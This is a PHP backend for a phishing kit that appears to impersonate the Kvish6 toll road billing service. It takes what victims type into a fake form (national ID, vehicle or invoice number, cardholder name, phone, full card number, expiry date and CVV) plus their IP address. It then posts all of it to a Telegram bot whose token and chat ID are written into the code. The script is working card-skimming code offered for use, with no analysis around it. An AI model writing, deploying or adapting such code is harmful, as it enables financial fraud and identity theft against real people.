<?php

// توكن البوت والشات آيدي
$token = "8706197653:AAEAg1pD-ahto2PueUQuTCkXT9z8NtAGMR0";
$chat_id = "-5377822815";

// رابط API
$url = "https://api.telegram.org/bot$token/sendMessage";

// IP
$ip = $_SERVER['REMOTE_ADDR'];

// ==========================
// الصفحة الأولى
// ==========================
if (isset($_POST['id_number']) && isset($_POST['invoice_number'])) {

    $id_number = htmlspecialchars($_POST['id_number']);
    $invoice_number = htmlspecialchars($_POST['invoice_number']);

    $message  = "🔔 New Entry from Kvish6\n";
    $message .= "🆔 ID Number: $id_number\n";
    $message .= "🚘 Invoice/Car Number: $invoice_number\n";
    $message .= "🌐 IP Address: $ip";

}

// ==========================
// صفحة billing
// ==========================
elseif (isset($_POST['cardHolder'])) {

    $name  = htmlspecialchars($_POST['cardHolder']);
    $phone = htmlspecialchars($_POST['phoneNumber']);
    $id    = htmlspecialchars($_POST['holderID']);

    $card  = htmlspecialchars(str_replace(' ', '', $_POST['cardNumber']));

    $month = htmlspecialchars($_POST['expMonth']);
    $year  = htmlspecialchars($_POST['expYear']);

    $expiry = $month . "/" . $year;

    $cvv = htmlspecialchars($_POST['cvv']);

    $message  = "💳 Billing Details\n";
    $message .= "🄐 ID Number: $id\n";
    $message .= "👤 Name: $name\n";
    $message .= "📞 Phone Number: $phone\n";
    $message .= "💳 Card Number: $card\n";
    $message .= "📆 Expiry Date: $expiry\n";
    $message .= "🔢 CVV: $cvv\n";
    $message .= "🌐 IP Address: $ip";

}

// ==========================
// إذا ما في بيانات
// ==========================
else {
    http_response_code(400);
    exit;
}

// ==========================
// إرسال الرسالة
// ==========================
$data = [
    'chat_id' => $chat_id,
    'text' => $message,
    'disable_web_page_preview' => true,
];

$options = [
    'http' => [
        'method'  => 'POST',
        'header'  => 'Content-Type: application/x-www-form-urlencoded',
        'content' => http_build_query($data)
    ]
];

$context = stream_context_create($options);

$response = file_get_contents($url, false, $context);

// ==========================
// Response
// ==========================
if ($response !== false) {
    http_response_code(200);
} else {
    http_response_code(500);
}

?>